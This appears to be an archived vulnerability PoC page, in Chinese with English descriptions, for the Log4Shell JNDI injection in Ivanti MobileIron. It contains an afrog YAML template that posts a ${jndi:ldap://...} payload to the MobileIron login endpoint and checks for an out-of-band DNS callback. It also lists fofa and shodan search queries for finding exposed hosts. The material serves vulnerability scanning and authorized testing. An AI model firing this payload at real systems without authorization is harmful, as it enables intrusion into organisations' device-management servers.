---
title: 'ivanti-mobileiron-log4j-jndi-rce: Ivanti MobileIron Log4J JNDI RCE'
cve: ''
severity: 高危
type: ''
vendor: ivanti
product: Ivanti MobileIron
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ivanti-mobileiron-log4j-jndi-rce.yaml
biupoc_url: https://poc.biu.life/ti/h04nZ_yohCsokTKRpfak17CIiVGZNPN66iS98CPsIp9RCuWOoDMxJw5_rQvyR7n__HteRi4Uhty9IcUK44J65Jwfax7QZ_ksUL-W1h5f_9rc6w
references:
- https://hub.ivanti.com/s/article/Security-Bulletin-CVE-2021-44228-Remote-code-injection-in-Log4j
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
- https://www.rapid7.com/db/modules/exploit/linux/http/mobileiron_core_log4shell/
- https://sploitus.com/exploit?id=MSF:EXPLOIT-LINUX-HTTP-MOBILEIRON_CORE_LOG4SHELL-
- https://www.zdnet.com/article/mobileiron-customers-urged-to-patch-systems-due-to-potential-log4j-exploitation/
- https://www.quorumcyber.com/threat-intelligence/remote-code-execution-vulnerability-mitigation-for-mobileiron-products/
- https://digital.nhs.uk/cyber-alerts/2021/cc-3990
- https://forums.ivanti.com/s/article/Security-Bulletin-CVE-2021-44228-Remote-code-injection-in-Log4j?language=en_US
- https://cert.europa.eu/static/SecurityAdvisories/2021/CERT-EU-SA2021-070.pdf
- https://www.synacktiv.com/en/advisories/ivanti-epmm-mobileiron-core-multiple-vulnerabilities
---

# ivanti-mobileiron-log4j-jndi-rce: Ivanti MobileIron Log4J JNDI RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h04nZ_yohCsokTKRpfak17CIiVGZNPN66iS98CPsIp9RCuWOoDMxJw5_rQvyR7n__HteRi4Uhty9IcUK44J65Jwfax7QZ_ksUL-W1h5f_9rc6w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ivanti MobileIron
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ivanti MobileIron Apache Log4j2 <=2.14.1 JNDI in features used in configuration, log messages, and parameters do not protect against attacker controlled LDAP and other JNDI related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.fofa: MobileIronshodan: shodan-query: http.html:"MobileIron"

## PoC

```yaml
id: ivanti-mobileiron-log4j-jndi-rce

info:
  name: Ivanti MobileIron Log4J JNDI RCE
  author: meme-lord
  severity: critical
  verified: true
  description: |
    Ivanti MobileIron Apache Log4j2 <=2.14.1 JNDI in features used in configuration, log messages, and parameters do not protect against attacker controlled LDAP and other JNDI related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.
    fofa: MobileIron
    shodan: shodan-query: http.html:"MobileIron"
  remediation: Upgrade to version 2.14.2 or higher of MobileIron. If this is not possible, several Log4j exploit workarounds are available.
  reference:
    - https://github.com/advisories/GHSA-jfh8-c2jp-5v3q
    - https://www.lunasec.io/docs/blog/log4j-zero-day/
    - https://www.zdnet.com/article/mobileiron-customers-urged-to-patch-systems-due-to-potential-log4j-exploitation/
    - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-44228
  tags: jndi,log4j,rce,cve,cve2021,ivanti,mobileiron
  created: 2023/07/02

set:
  rooturl: request.url
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: POST
      path: /mifs/j_spring_security_check
      headers:
        Referer: "{{rooturl}}/mifs/user/login.jsp"
      body: |
        j_username=${jndi:ldap://{{oobDNS}}}&j_password=password&logincontext=employee
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_ivanti-mobileiron-log4j-jndi-rce-ivanti-mobileiron-log4j-jndi-rce.yaml`](../../pocs/2025/2025_ivanti-mobileiron-log4j-jndi-rce-ivanti-mobileiron-log4j-jndi-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ivanti-mobileiron-log4j-jndi-rce.yaml
- https://hub.ivanti.com/s/article/Security-Bulletin-CVE-2021-44228-Remote-code-injection-in-Log4j
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
- https://www.rapid7.com/db/modules/exploit/linux/http/mobileiron_core_log4shell/
- https://sploitus.com/exploit?id=MSF:EXPLOIT-LINUX-HTTP-MOBILEIRON_CORE_LOG4SHELL-
- https://www.zdnet.com/article/mobileiron-customers-urged-to-patch-systems-due-to-potential-log4j-exploitation/
- https://www.quorumcyber.com/threat-intelligence/remote-code-execution-vulnerability-mitigation-for-mobileiron-products/
- https://digital.nhs.uk/cyber-alerts/2021/cc-3990
- https://forums.ivanti.com/s/article/Security-Bulletin-CVE-2021-44228-Remote-code-injection-in-Log4j?language=en_US
- https://cert.europa.eu/static/SecurityAdvisories/2021/CERT-EU-SA2021-070.pdf
- https://www.synacktiv.com/en/advisories/ivanti-epmm-mobileiron-core-multiple-vulnerabilities
